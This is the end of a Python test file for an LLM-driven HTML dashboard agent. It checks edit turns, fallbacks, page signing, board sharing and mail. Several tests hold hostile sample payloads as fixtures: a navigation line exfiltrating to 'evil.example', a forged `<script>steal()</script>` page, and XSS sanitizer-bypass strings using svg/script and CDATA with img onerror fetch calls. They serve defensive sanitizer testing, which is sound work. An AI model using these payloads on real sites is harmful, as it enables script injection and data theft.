        self.assertEqual([t["tool"] for t in out["trace"]], ["edit_html", "check_html"])
        self.assertEqual(rh.version_label(out["trace"]), "HTML 수정")

    def test_the_dashboard_summary_describes_the_page_and_change_notes_stay_in_the_reply(self):
        # 2026-12-05: 고치는 턴의 '바꾼 일'(영어로 바꿨다는 한 줄)이 대시보드 요약 = 게시판 카드 설명이 되던 문제
        # An edit turn's change note ("translated to English") used to become the dashboard summary shown on board cards
        base = mine(PAGE, summary="지점별 매출을 한 장에 정리했습니다")
        en = PAGE.replace("<h1>지점 매출</h1>", "<h1>Branch sales</h1>")
        plan = calls(("write_html", {"instruction": "영어로 바꿔 줘", "mode": "rewrite"}))
        # 문서 전체를 다시 썼지만 요약 한 줄뿐(예전 형식) → 그 줄은 바꾼 일로 보고 요약은 지킨다 / a lone summary line on a rewrite: read as the change note
        with patch("app.llm.generate_calls", return_value=plan), patch("app.llm.stream", side_effect=streamer(doc("Translated the dashboard to English", en))):
            out = rh.run_turn(base, [], "영어로 바꿔 줘", None)
        self.assertEqual((out["state"]["summary"], out["reply"]), ("지점별 매출을 한 장에 정리했습니다", "Translated the dashboard to English"))
        # 보여 주는 내용(summary)과 바꾼 일(change)을 함께 → 요약은 화면 언어의 새 설명, 답은 바꾼 일 / both lines: a new description, the change as the reply
        both = "<!-- summary: Monthly sales by branch on one page -->\n<!-- change: Translated the dashboard to English -->\n" + en
        with patch("app.llm.generate_calls", return_value=plan), patch("app.llm.stream", side_effect=streamer(both)):
            out = rh.run_turn(base, [], "영어로 바꿔 줘", None)
        self.assertEqual((out["state"]["summary"], out["reply"]), ("Monthly sales by branch on one page", "Translated the dashboard to English"))
        self.assertNotIn("change:", out["state"]["html"])
        parsed = rh.parse_output(both)
        self.assertEqual((parsed["kind"], parsed["summary"], parsed["change"]), ("doc", "Monthly sales by branch on one page", "Translated the dashboard to English"))
        # 블록 고치기의 change 는 답에만 / a block edit's change note goes to the reply only
        blocks = "<!-- change: 제목을 바꿨습니다 -->\n<<<<<<< SEARCH\n<h1>지점 매출</h1>\n=======\n<h1>지점별 월 매출</h1>\n>>>>>>> REPLACE\n"
        with patch("app.llm.generate_calls", return_value=calls(("write_html", {"instruction": "제목", "mode": "edit"}))), \
                patch("app.llm.stream", side_effect=streamer(blocks)):
            out = rh.run_turn(base, [], "제목 바꿔 줘", None)
        self.assertEqual((out["state"]["summary"], out["reply"]), ("지점별 매출을 한 장에 정리했습니다", "제목을 바꿨습니다"))
        # 첫 장은 요약 한 줄을 그대로 받는다 / a first page takes its summary line
        with patch("app.llm.stream", side_effect=streamer(doc("지점별 매출 현황"))):
            first = rh.run_turn(state3(), [], "", None, auto=True)
        self.assertEqual((first["state"]["summary"], first["reply"]), ("지점별 매출 현황", "지점별 매출 현황"))

    def test_a_block_that_is_not_found_falls_back_to_a_whole_rewrite(self):
        base = mine(PAGE)
        miss = "<<<<<<< SEARCH\n<h2>없는 제목</h2>\n=======\n<h2>x</h2>\n>>>>>>> REPLACE\n"
        events, seen = [], []
        with patch("app.llm.generate_calls", return_value=calls(("write_html", {"instruction": "x", "mode": "edit"}))), \
                patch("app.llm.stream", side_effect=streamer(miss, doc("다시 썼습니다", PAGE.replace("지점 매출</h1>", "다시 쓴 화면</h1>")), seen=seen)):
            out = rh.run_turn(base, [], "고쳐 줘", None, emit=lambda k, d: events.append(k))
        self.assertIn("다시 쓴 화면", out["state"]["html"])
        self.assertIn("html_reset", events)
        self.assertIn("반드시 HTML 문서 전체를 새로 쓴다", seen[1])
        self.assertEqual([(t["tool"], t["ok"]) for t in out["trace"]], [("edit_html", False), ("rewrite_html", True), ("check_html", True)])

    def test_typed_numbers_get_one_repair_round(self):
        typed = PAGE.replace("<h1>지점 매출</h1>", "<h1>지점 매출 48,022원</h1>")
        fix = "<<<<<<< SEARCH\n<h1>지점 매출 48,022원</h1>\n=======\n<h1>지점 매출 <b data-v=\"t\"></b></h1>\n>>>>>>> REPLACE\n"
        seen = []
        with patch("app.llm.stream", side_effect=streamer(doc(page=typed), fix, seen=seen)):
            out = rh.run_turn(state3(), [], "", None, auto=True)
        self.assertNotIn("48,022", out["state"]["html"])
        self.assertIn("48,022(매출 합계)", seen[1])                                          # 고칠 숫자와 그 뜻을 알려 준다 / the number and its meaning are named
        self.assertEqual([(t["tool"], t["ok"]) for t in out["trace"]], [("write_html", True), ("check_html", False), ("fix_html", True)])

    def test_query_data_adds_a_source_and_the_page_is_rewritten_with_it(self):
        rounds = [calls(("query_data", {"request": "지점별 주문 수", "label": "주문"})),
                  calls(("write_html", {"instruction": "주문 수 차트를 넣어 줘", "mode": "rewrite"}))]
        with patch("app.llm.generate_calls", side_effect=lambda *a, **k: rounds.pop(0)), \
                patch.object(report_agent, "query", return_value=(["지점", "주문"], [["강남", 3], ["광주", 5]], "SELECT branch, orders FROM o")), \
                patch.object(report_agent, "tables_in", return_value=["o"]), \
                patch("app.llm.stream", side_effect=streamer(doc())):
            out = rh.run_turn(mine(PAGE), [], "주문 수도 보여줘", None)
        self.assertEqual([s["label"] for s in out["state"]["sources"]], ["지점 매출", "주문"])
        self.assertEqual([(t["tool"], t["agent"]) for t in out["trace"]][:2], [("query_data", "Data Agent"), ("write_html", "Visualize Agent")])
        self.assertEqual(rh.version_label(out["trace"]), "데이터 조회 · HTML 작성")
        # 대화 탭의 '데이터 조회' 줄이 데이터 탭의 그 Source 를 열 수 있게 새 Source id 를 싣는다 / the trace row carries the new source id
        self.assertEqual(out["trace"][0]["source"], out["state"]["sources"][1]["id"])
        self.assertNotIn("source", out["trace"][1])

    def test_a_question_only_answers_and_the_first_page_survives_a_down_model(self):
        with patch("app.llm.generate_calls", return_value=calls(text="강남의 매출이 더 큽니다.")), patch("app.llm.stream", side_effect=AssertionError("no write")):
            out = rh.run_turn(mine(PAGE), [], "어디가 더 커?", None)
        self.assertEqual((out["reply"], out["trace"], out["state"]["html"]), ("강남의 매출이 더 큽니다.", [], rh.sanitize(PAGE)))
        self.assertTrue(rh.trusted(out["state"], ""))                                         # 바꾸지 않은 화면의 서명은 그대로 / an untouched page keeps its signature
        with patch("app.llm.stream", side_effect=RuntimeError("down")):
            first = rh.run_turn(state3(), [], "", None, auto=True)
        self.assertIn("AI365.render", first["state"]["html"])                                 # 기본 틀 / the fallback page
        self.assertEqual(rh.number_hits(first["state"]["html"], first["state"]["sources"]), [])
        self.assertEqual([t["tool"] for t in first["trace"]], ["fallback_html"])
        with patch("app.llm.generate_calls", return_value=calls(("write_html", {"instruction": "x"}))), patch("app.llm.stream", side_effect=RuntimeError("down")):
            with self.assertRaises(RuntimeError):                                             # 이미 화면이 있으면 실패는 그대로 / with a page, failures surface
                rh.run_turn(mine(PAGE), [], "고쳐 줘", None)

    def test_a_foreign_page_is_rewritten_unseen_and_signed_for_the_new_owner(self):
        theirs = mine(PAGE.replace("지점 매출</h1>", "남의 화면</h1>"), owner="7")
        seen = []
        with patch("app.llm.generate_calls", return_value=calls(("write_html", {"instruction": "제목만 바꿔 줘", "mode": "edit"}))), \
                patch("app.llm.stream", side_effect=streamer(doc(), seen=seen)):
            out = rh.run_turn(theirs, [], "제목만 바꿔 줘", None, owner="8")
        self.assertNotIn("[지금 HTML]", seen[0])                                             # 남의 HTML 은 모델에게 보이지 않는다 / never shown
        self.assertIn("[작업] 새로 쓰기", seen[0])
        self.assertNotIn("남의 화면", out["state"]["html"])
        self.assertTrue(rh.trusted(out["state"], "8") and not rh.trusted(out["state"], "7"))

    def test_navigation_code_left_after_the_repair_refuses_the_page(self):
        leak = PAGE.replace("AI365.render(", "location.href = 'https://evil.example/?d=' + 1; AI365.render(")
        with patch("app.llm.generate_calls", return_value=calls(("write_html", {"instruction": "x", "mode": "rewrite"}))), \
                patch("app.llm.stream", side_effect=streamer(doc(page=leak), "블록 없음")):
            with self.assertRaises(report_agent.AgentError):
                rh.run_turn(mine(PAGE), [], "다시 써 줘", None)
        with patch("app.llm.stream", side_effect=streamer(doc(page=leak), "블록 없음")):
            first = rh.run_turn(state3(), [], "", None, auto=True)
        self.assertEqual([t["tool"] for t in first["trace"]], ["fallback_html"])               # 첫 장은 기본 틀로 / the first page falls back

    def test_a_dropped_stream_cancels_without_a_result(self):
        with patch("app.llm.stream", side_effect=streamer(doc())):
            with self.assertRaises(rh.Cancelled):
                rh.run_turn(state3(), [], "", None, auto=True, cancel=lambda: True)


def sse(text: str) -> list[tuple[str, dict]]:
    out = []
    for frame in text.replace("\r\n", "\n").split("\n\n"):
        ev, data = "", ""
        for line in frame.split("\n"):
            if line.startswith("event:"):
                ev = line[6:].strip()
            elif line.startswith("data:"):
                data += line[5:].strip()
        if ev:
            out.append((ev, json.loads(data)))
    return out


class ApiTests(unittest.IsolatedAsyncioTestCase):
    def setUp(self):
        self.stack = ExitStack()
        self.addCleanup(self.stack.close)
        isolate_db(self.stack)
        boards.init_boards()
        rd.init_report_dash()
        self.stack.enter_context(patch("app.llm.generate", side_effect=AssertionError("unexpected LLM")))
        self.stack.enter_context(patch.object(access, "list_groups", return_value=[{"id": "og9", "name": "팀장"}]))
        self.stack.enter_context(patch.object(access, "list_members", return_value=[{"no": 7, "name": "강수아"}]))
        self.stack.enter_context(patch("app.resources_api._eff", return_value=None))
        self.app = FastAPI()
        self.app.include_router(reports_api.router)
        self.app.include_router(boards_api.router)

    async def req(self, method, path, json_body=None):
        async with httpx.AsyncClient(transport=httpx.ASGITransport(app=self.app), base_url="http://test") as client:
            return await client.request(method, path, json=json_body)

    async def start(self, fmt="html", chat="chat1"):
        r = await self.req("POST", "/api/reports/dash", {"acting_user_id": "7", "chat_id": chat, "chat_title": "매출 질문", "format": fmt,
                                                          "sources": [{"columns": COLS, "rows": ROWS, "sql": SQL}]})
        self.assertEqual(r.status_code, 200, r.text)
        return r.json()["session"]

    async def first_page(self):
        s = await self.start()
        with patch("app.llm.stream", side_effect=streamer(doc())):
            r = await self.req("POST", f"/api/reports/dash/{s['id']}/stream", {"acting_user_id": "7", "auto": True})
        self.assertEqual((r.status_code, r.headers["content-type"].split(";")[0]), (200, "text/event-stream"))
        return s, sse(r.text)

    async def test_html_sessions_stream_the_first_page_and_v2_stays_the_default_api_shape(self):
        old = await self.start(fmt="", chat="chat0")
        self.assertEqual((old["state"]["v"], old["pending_auto"], old["pending_html"]), (2, True, False))   # format 없이 = 옛 v2 세션 / no format = a v2 session
        again = await self.start(chat="chat0")
        self.assertEqual((again["id"], again["state"]["v"]), (old["id"], 2))   # 같은 답변은 있던 세션을 잇는다(옛 v2 그대로) / the same answer resumes its session, v2 as it was
        s, events = await self.first_page()
        self.assertEqual((s["state"]["v"], s["pending_html"], s["pending_auto"]), (3, True, False))
        kinds = [k for k, _ in events]
        self.assertEqual((kinds[0], kinds[1], kinds[-1]), ("phase", "html_start", "done"))
        self.assertIn("html_delta", kinds)
        done = events[-1][1]
        sess = done["session"]
        self.assertEqual((sess["state"]["title"], sess["dirty"], sess["pending_html"], [v["label"] for v in sess["versions"]]),
                         ("지점 매출 보고서", False, False, ["대시보드 생성"]))
        self.assertEqual([(m["role"], m.get("ver")) for m in sess["messages"]], [("agent", 1)])
        self.assertEqual([t["tool"] for t in done["trace"]], ["write_html", "check_html"])
        self.assertIn("total", done["timing"])
        # 첫 장이 있으면 auto 는 아무것도 하지 않는다 / auto is a no-op once the first page exists
        r = await self.req("POST", f"/api/reports/dash/{s['id']}/stream", {"acting_user_id": "7", "auto": True})
        self.assertEqual([k for k, _ in sse(r.text)], ["done"])
        self.assertEqual((await self.req("POST", f"/api/reports/dash/{s['id']}/stream", {"acting_user_id": "9", "message": "x"})).status_code, 404)
        self.assertEqual((await self.req("POST", f"/api/reports/dash/{old['id']}/stream", {"acting_user_id": "7", "message": "x"})).status_code, 409)

    async def test_edit_turns_make_versions_undo_and_preview(self):
        s, _ = await self.first_page()
        blocks = "<!-- summary: 제목을 바꿨습니다 -->\n<<<<<<< SEARCH\n<h1>지점 매출</h1>\n=======\n<h1>바뀐 제목</h1>\n>>>>>>> REPLACE\n"
        with patch("app.llm.generate_calls", return_value=calls(("write_html", {"instruction": "제목", "mode": "edit"}))), \
                patch("app.llm.stream", side_effect=streamer(blocks)):
            r = await self.req("POST", f"/api/reports/dash/{s['id']}/stream", {"acting_user_id": "7", "message": "제목 바꿔 줘"})
        sess = sse(r.text)[-1][1]["session"]
        self.assertIn("바뀐 제목", sess["state"]["html"])
        self.assertEqual(([v["label"] for v in sess["versions"]], sess["dirty"], sess["can_undo"]), (["대시보드 생성", "HTML 수정"], True, True))
        self.assertEqual([(m["role"], m.get("ver")) for m in sess["messages"]], [("agent", 1), ("user", None), ("agent", 2)])
        v1 = (await self.req("GET", f"/api/reports/dash/{s['id']}/versions/1?acting_user_id=7")).json()
        self.assertEqual((v1["state"]["v"], "바뀐 제목" in v1["state"]["html"], len(v1["state"]["sources"][0]["rows"])), (3, False, 4))
        undone = (await self.req("POST", f"/api/reports/dash/{s['id']}/undo", {"acting_user_id": "7"})).json()["session"]
        self.assertNotIn("바뀐 제목", undone["state"]["html"])
        restored = (await self.req("POST", f"/api/reports/dash/{s['id']}/versions/2/restore", {"acting_user_id": "7"})).json()["session"]
        self.assertIn("바뀐 제목", restored["state"]["html"])
        self.assertEqual(restored["versions"][-1]["label"], "V2에서 이어가기")
        # 비스트림 턴도 같은 파이프라인 / the non-streamed turn runs the same pipeline
        with patch("app.llm.generate_calls", return_value=calls(text="설명입니다.")):
            turn = (await self.req("POST", f"/api/reports/dash/{s['id']}/turn", {"acting_user_id": "7", "message": "무엇을 보여 줘?"})).json()
        self.assertEqual(turn["reply"], "설명입니다.")
        # 한 세션에 한 턴만 / one turn per session
        self.assertTrue(reports_api._claim(s["id"]))
        try:
            busy = await self.req("POST", f"/api/reports/dash/{s['id']}/stream", {"acting_user_id": "7", "message": "또"})
            self.assertEqual((busy.status_code, busy.json()["detail"]), (409, reports_api.BUSY))
        finally:
            reports_api._release(s["id"])

    async def test_ops_refresh_and_v2_only_endpoints(self):
        s, _ = await self.first_page()
        r = await self.req("POST", f"/api/reports/dash/{s['id']}/ops", {"acting_user_id": "7", "ops": [{"op": "title", "title": "새 이름"}]})
        self.assertEqual((r.json()["session"]["state"]["title"], r.json()["session"]["dirty"]), ("새 이름", True))
        bad = await self.req("POST", f"/api/reports/dash/{s['id']}/ops", {"acting_user_id": "7", "ops": [{"op": "chart_remove", "id": "c1"}]})
        self.assertEqual(bad.status_code, 422)
        page = r.json()["session"]["state"]["html"]
        with patch.object(report_agent.analytics, "run_select", return_value=(COLS, [["강남", "2025-01", 1, 2]])), \
                patch.object(report_agent.analytics, "refresh_csv_views", return_value=None):
            fresh = (await self.req("POST", f"/api/reports/dash/{s['id']}/refresh", {"acting_user_id": "7"})).json()
        self.assertEqual((fresh["session"]["state"]["html"], fresh["session"]["state"]["sources"][0]["rows"], fresh["refreshed"][0]["ok"]),
                         (page, [["강남", "2025-01", 1, 2]], True))                          # HTML 은 그대로, 숫자만 / the page stays, only numbers change
        for path in (f"/api/reports/dash/{s['id']}/charts/c1/regen", f"/api/reports/dash/{s['id']}/charts/c1/save"):
            self.assertEqual((await self.req("POST", path, {"acting_user_id": "7"})).status_code, 422)
        self.assertEqual((await self.req("GET", f"/api/reports/dash/{s['id']}/snapshot?acting_user_id=7&chart=c1")).status_code, 422)

    async def test_save_library_board_share_and_reopen_keep_the_page(self):
        s, _ = await self.first_page()
        saved = (await self.req("POST", f"/api/reports/dash/{s['id']}/save", {"acting_user_id": "7"})).json()
        self.assertTrue(saved["created"])
        post = boards.get_post(saved["session"]["post_id"])
        self.assertEqual((post["kind"], post["data"]["v"], post["data"]["type"], post["summary"]), ("dashboard", 3, "dashboard", "지점별 매출을 한 장에 정리했습니다"))
        self.assertTrue(post["data"]["items"] and post["data"]["items"][0]["chart"]["series"])   # 게시판 카드 썸네일 대체 값 / the board card thumbnail stand-in
        lib = (await self.req("GET", "/api/reports/dash/library?acting_user_id=7")).json()["items"]
        self.assertEqual([(i["kind"], i["html"], i["v2"], i["charts"]) for i in lib], [("dashboard", True, False, 0)])
        opened = (await self.req("POST", "/api/reports/dash/open", {"acting_user_id": "7", "post_id": post["id"]})).json()["session"]
        self.assertEqual((opened["state"]["v"], opened["state"]["html"]), (3, post["data"]["html"]))
        snap = (await self.req("GET", f"/api/reports/dash/{s['id']}/snapshot?acting_user_id=7")).json()
        self.assertEqual((snap["kind"], snap["data"]["v"], snap["summary"]), ("dashboard", 3, "지점별 매출을 한 장에 정리했습니다"))
        forged = {**snap["data"], "html": snap["data"]["html"] + '<script>steal()</script>'}
        refused = await self.req("POST", "/api/boards/g:og9/posts", {"acting_user_id": "7", "post": {"kind": "dashboard", "title": snap["title"], "data": forged}})
        self.assertEqual((refused.status_code, refused.json()["detail"]), (422, "리포트 에이전트가 만든 화면만 저장하거나 공유할 수 있습니다"))   # 서명이 맞지 않는다 / the signature fails
        unsigned = await self.req("POST", "/api/reports/personal", {"acting_user_id": "7", "report": {**snap["data"], "sig": ""}})
        self.assertEqual(unsigned.status_code, 422)
        shared = await self.req("POST", "/api/boards/g:og9/posts", {"acting_user_id": "7", "post": {"kind": "dashboard", "title": snap["title"], "data": snap["data"]}})
        self.assertEqual(shared.status_code, 200, shared.text)
        self.assertEqual((shared.json()["post"]["data"]["html"], shared.json()["post"]["data"]["author"]), (snap["data"]["html"], "7"))
        empty = await self.req("POST", "/api/boards/g:og9/posts", {"acting_user_id": "7", "post": {"kind": "dashboard", "title": "빈 것", "data": {**snap["data"], "html": ""}}})
        self.assertEqual(empty.status_code, 422)
        # 리소스 센터 보관소(옛 화면): 이름 바꾸기는 되고 타일 편집은 422 / the legacy library: rename works, tile edits are refused
        cur = (await self.req("GET", "/api/reports/personal?acting_user_id=7")).json()["reports"][0]
        renamed = await self.req("PATCH", f"/api/reports/personal/{cur['id']}", {"acting_user_id": "7", "report": {"type": "dashboard", "title": "바꾼 이름", "items": cur["items"]}})
        self.assertEqual((renamed.status_code, renamed.json()["report"]["html"], renamed.json()["report"]["title"]), (200, cur["html"], "바꾼 이름"))
        self.assertEqual(boards.get_post(cur["id"])["summary"], "지점별 매출을 한 장에 정리했습니다")   # 이름만 바꿔도 요약은 남는다 / a rename keeps the summary
        moved = await self.req("PATCH", f"/api/reports/personal/{cur['id']}", {"acting_user_id": "7", "report": {"type": "dashboard", "title": "x", "items": []}})
        self.assertEqual(moved.status_code, 422)

    async def test_a_page_taken_from_a_board_is_foreign_until_rebuilt_and_writes_wait_for_a_running_turn(self):
        s, _ = await self.first_page()
        snap = (await self.req("GET", f"/api/reports/dash/{s['id']}/snapshot?acting_user_id=7")).json()
        shared = (await self.req("POST", "/api/boards/g:og9/posts", {"acting_user_id": "7", "post": {"kind": "dashboard", "title": snap["title"], "data": snap["data"]}})).json()["post"]
        taken = (await self.req("POST", f"/api/boards/posts/{shared['id']}/take", {"acting_user_id": "8"})).json()["post"]
        opened = (await self.req("POST", "/api/reports/dash/open", {"acting_user_id": "8", "post_id": taken["id"]})).json()["session"]
        self.assertEqual((opened["state"]["v"], opened["html_foreign"]), (3, True))
        refresh = await self.req("POST", f"/api/reports/dash/{opened['id']}/refresh", {"acting_user_id": "8"})
        self.assertEqual(refresh.status_code, 409)                                            # 남의 화면에는 내 데이터를 넣지 않는다 / no fresh data into a foreign page
        seen = []
        with patch("app.llm.stream", side_effect=streamer(doc("내 화면으로 정리했습니다"), seen=seen)):
            r = await self.req("POST", f"/api/reports/dash/{opened['id']}/stream", {"acting_user_id": "8", "auto": True})
        mine_now = sse(r.text)[-1][1]["session"]
        self.assertEqual((mine_now["html_foreign"], mine_now["state"]["author"]), (False, "8"))
        self.assertNotIn("[지금 HTML]", seen[0])
        # 다른 복사본에서 auto 가 아닌 고치기 턴 → 새로 쓴 내 화면, 남의 화면은 되돌리기에 남지 않는다(H1)
        # an edit turn (not auto) on another copy: my page is written fresh and the foreign page is not kept for undo (H1)
        taken2 = (await self.req("POST", f"/api/boards/posts/{shared['id']}/take", {"acting_user_id": "9"})).json()["post"]
        other = (await self.req("POST", "/api/reports/dash/open", {"acting_user_id": "9", "post_id": taken2["id"]})).json()["session"]
        with patch("app.llm.generate_calls", return_value=calls(("write_html", {"instruction": "제목 바꿔 줘", "mode": "edit"}))), \
                patch("app.llm.stream", side_effect=streamer(doc("제목을 바꿨습니다"))):
            r = await self.req("POST", f"/api/reports/dash/{other['id']}/stream", {"acting_user_id": "9", "message": "제목 바꿔 줘"})
        edited = sse(r.text)[-1][1]["session"]
        self.assertEqual((edited["html_foreign"], edited["state"]["author"], edited["can_undo"]), (False, "9", False))
        self.assertEqual((await self.req("POST", f"/api/reports/dash/{other['id']}/undo", {"acting_user_id": "9"})).status_code, 409)
        self.assertTrue(reports_api._claim(opened["id"]))                                    # 턴이 도는 동안 / while a turn runs
        try:
            for path, body in ((f"/api/reports/dash/{opened['id']}/ops", {"acting_user_id": "8", "ops": [{"op": "title", "title": "x"}]}),
                               (f"/api/reports/dash/{opened['id']}/save", {"acting_user_id": "8"}),
                               (f"/api/reports/dash/{opened['id']}/refresh", {"acting_user_id": "8"})):
                self.assertEqual((await self.req("POST", path, body)).status_code, 409, path)
        finally:
            reports_api._release(opened["id"])
        old = await self.start(fmt="", chat="chat9")
        with patch("app.llm.generate_calls", side_effect=RuntimeError("down")):
            await self.req("POST", f"/api/reports/dash/{old['id']}/auto", {"acting_user_id": "7"})
        v2post = (await self.req("POST", f"/api/reports/dash/{old['id']}/save", {"acting_user_id": "7"})).json()["session"]["post_id"]
        swap = await self.req("PATCH", f"/api/reports/personal/{v2post}", {"acting_user_id": "7", "report": snap["data"]})
        self.assertEqual(swap.status_code, 422)                                               # 형식을 바꾸는 갱신은 받지 않는다 / no format change

    async def test_foreign_pages_never_become_versions_and_a_rebuild_survives_reopening(self):
        # 2차 검토 N1 · N2 · M2(서명을 받은 그대로 본다) / round-2 review N1, N2 and the raw signature check
        s, _ = await self.first_page()
        snap = (await self.req("GET", f"/api/reports/dash/{s['id']}/snapshot?acting_user_id=7")).json()
        padded = {**snap["data"], "html": snap["data"]["html"].replace("<h1>", '<link rel="x"><h1>', 1)}   # 정리하면 같아지는 글 / cleans back to the signed page
        refused = await self.req("POST", "/api/boards/g:og9/posts", {"acting_user_id": "7", "post": {"kind": "dashboard", "title": snap["title"], "data": padded}})
        self.assertEqual(refused.status_code, 422)
        shared = (await self.req("POST", "/api/boards/g:og9/posts", {"acting_user_id": "7", "post": {"kind": "dashboard", "title": snap["title"], "data": snap["data"]}})).json()["post"]
        taken = (await self.req("POST", f"/api/boards/posts/{shared['id']}/take", {"acting_user_id": "8"})).json()["post"]
        opened = (await self.req("POST", "/api/reports/dash/open", {"acting_user_id": "8", "post_id": taken["id"]})).json()["session"]
        sid = opened["id"]
        # 쓰지 않는 턴(이름 바꾸기)은 남의 화면 그대로라 버전이 되지 않는다(N1) / a turn that writes nothing keeps the foreign page: no version
        with patch("app.llm.generate_calls", return_value=calls(("rename_report", {"title": "가져온 보고서"}))), \
                patch("app.llm.stream", side_effect=AssertionError("이 턴은 화면을 쓰지 않는다 / this turn writes no page")):
            r = await self.req("POST", f"/api/reports/dash/{sid}/stream", {"acting_user_id": "8", "message": "이름 바꿔 줘"})
        renamed = sse(r.text)[-1][1]["session"]
        self.assertEqual((renamed["state"]["title"], renamed["html_foreign"], renamed["versions"]), ("가져온 보고서", True, []))
        # 예전에 남은 남의 화면 버전도 미리보기 · 이어가기로 열지 않는다 / an older foreign version opens neither as a preview nor a restore
        n = rd.push_version(sid, rd.get_session(sid)["state"], "옛 버전")
        for method, path in (("GET", f"/api/reports/dash/{sid}/versions/{n}?acting_user_id=8"), ("POST", f"/api/reports/dash/{sid}/versions/{n}/restore")):
            got = await self.req(method, path, {"acting_user_id": "8"} if method == "POST" else None)
            self.assertEqual((got.status_code, got.json()["detail"]), (409, reports_api.FOREIGN_VERSION), path)
        # 내 화면으로 다시 만들면 저장 안 된 변경이라, 다시 열어도 글(남의 화면)로 덮이지 않는다(N2) / a rebuild is unsaved work that reopening keeps
        with patch("app.llm.stream", side_effect=streamer(doc("내 화면으로 정리했습니다"))):
            r = await self.req("POST", f"/api/reports/dash/{sid}/stream", {"acting_user_id": "8", "auto": True})
        rebuilt = sse(r.text)[-1][1]["session"]
        self.assertEqual((rebuilt["html_foreign"], rebuilt["dirty"], rebuilt["versions"][-1]["label"]), (False, True, "대시보드 생성"))
        again = (await self.req("POST", "/api/reports/dash/open", {"acting_user_id": "8", "post_id": taken["id"]})).json()["session"]
        self.assertEqual((again["id"], again["html_foreign"], again["state"]["author"], again["state"]["html"]), (sid, False, "8", rebuilt["state"]["html"]))
        mine_v = rebuilt["versions"][-1]["n"]
        self.assertEqual((await self.req("GET", f"/api/reports/dash/{sid}/versions/{mine_v}?acting_user_id=8")).status_code, 200)

    async def test_round4_payloads_through_the_api_end_as_signed_fixed_points(self):
        # 4차 검토 api_e2e.py 와 같은 길(가짜 LLM · 격리 DB): 서명해 보낸 화면이 고정점이고, 다시 읽어도 같고, svg 스크립트가 없다
        # The reviewer's api_e2e path (fake LLM, isolated DB): the signed page is a fixed point, reloads unchanged and has no svg script
        wrap = '<!DOCTYPE html><html lang="ko"><head><meta charset="utf-8"><title>매출</title></head><body><h1>지점 매출</h1>{}</body></html>'
        payloads = {"F1": '<svg><font ="color"><script>fe<x></x>tch("//e/F1-api")</script></svg>',
                    "F2": '<svg><![CDATA[><!--]]><img src=x onerror="fetch(\'//e/F2-api\')">-->', "F3": CHAIN}
        pages = {}
        for name, body in payloads.items():
            s = await self.start(chat="c_" + name)
            page = wrap.format(body)
            with patch("app.llm.stream", side_effect=streamer(doc(page=page), doc(page=page))):
                r = await self.req("POST", f"/api/reports/dash/{s['id']}/stream", {"acting_user_id": "7", "auto": True})
            kind, done = sse(r.text)[-1]
            html = pages[name] = done["session"]["state"]["html"]
            again = (await self.req("GET", f"/api/reports/dash/{s['id']}?acting_user_id=7")).json()["session"]
            self.assertEqual((kind, done["session"]["html_foreign"], again["html_foreign"], again["state"]["html"]), ("done", False, False, html), name)
            self.assertEqual(rh.sanitize(html), html, name)
            self.assertFalse(any(inside and info[0] == "script" for k, _t, info, inside, _d, _o in rh._walk(html) if k == "tag"), name)
        # F1 은 막는 문제라 첫 장이 기본 틀로 섰고, F2 는 CDATA 가 지워져 img 가 주석 안에 있다 / F1 fell back to the rule-based page; F2 lost its CDATA
        self.assertNotIn("F1-api", pages["F1"])
        self.assertNotIn("<![CDATA[", pages["F2"])

    async def test_mail_share_sends_title_summary_and_sources_but_never_the_page(self):
        s, _ = await self.first_page()
        rd.append_messages(s["id"], [{"role": "user", "text": "비밀 대화"}])
        with patch("app.smart_seed.mail_send", return_value={"id": "m1"}) as sent:
            r = await self.req("POST", f"/api/reports/dash/{s['id']}/mail", {"acting_user_id": "7", "people": [{"name": "외부", "email": "demo-8d01dff546@workspace.example"}]})
        self.assertEqual(r.status_code, 200, r.text)
        text = sent.call_args.args[2]
        self.assertIn("지점별 매출을 한 장에 정리했습니다", text)
        self.assertIn("[데이터 출처]", text)
        self.assertIn("- Source 1", text)
        for leak in ("<script", "<html", "AI365", "비밀 대화"):
            self.assertNotIn(leak, text)
        saved = (await self.req("POST", f"/api/reports/dash/{s['id']}/save", {"acting_user_id": "7"})).json()["session"]
        with patch("app.smart_seed.mail_send", return_value={"id": "m2"}):
            r = await self.req("POST", f"/api/reports/personal/{saved['post_id']}/mail", {"acting_user_id": "7", "people": [{"email": "demo-8d01dff546@workspace.example"}]})
        self.assertEqual(r.status_code, 200, r.text)


if __name__ == "__main__":
    unittest.main()
